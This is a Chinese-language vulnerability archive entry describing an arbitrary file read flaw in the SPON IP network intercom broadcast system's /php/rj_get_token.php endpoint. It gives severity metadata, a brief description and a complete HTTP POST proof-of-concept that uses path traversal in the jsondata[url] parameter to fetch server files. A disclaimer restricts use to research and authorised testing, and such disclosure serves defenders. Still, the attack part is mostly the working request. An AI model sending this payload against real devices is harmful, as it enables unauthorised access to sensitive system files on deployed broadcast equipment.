---
title: SPON IP网络对讲广播系统 /php/rj_get_token.php 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: SPON
published: '2022-01-07'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2022-3218.html
biupoc_url: https://poc.biu.life/ti/Vn25g7gogLKgEbKbuSs1pJO34u6zGm38j2L-8hw5DyqDzCzdZbN1KB3KD9_cD6gHye3UJgM1C3M3KA01CmQSQqkbRU90ccq_kyHj4XistokTPXBsi6meaJ12ulooJ851ggzkM2pewM6S
references:
- https://www.ddpoc.com/DVB-2022-3218.html
---

# SPON IP网络对讲广播系统 /php/rj_get_token.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vn25g7gogLKgEbKbuSs1pJO34u6zGm38j2L-8hw5DyqDzCzdZbN1KB3KD9_cD6gHye3UJgM1C3M3KA01CmQSQqkbRU90ccq_kyHj4XistokTPXBsi6meaJ12ulooJ851ggzkM2pewM6S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：SPON
- **收录日期**：2022-01-07
- **PoC 状态**：Public

## 描述

世邦通信股份有限公司 SPON IP网络对讲广播系统 /php/rj_get_token.php 存在任意文件读取漏洞,攻击者可利用该漏洞获取系统敏感信息等.

## PoC

```http
POST /php/rj_get_token.php HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 32
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1944.0 Safari/537.36

jsondata[url]=../php/getjson.php
```

独立文件：[`pocs/2022/2022_spon-ip网络对讲广播系统-php-rj-get-token-php-任意文件读取漏洞.http`](../../pocs/2022/2022_spon-ip网络对讲广播系统-php-rj-get-token-php-任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2022-3218.html
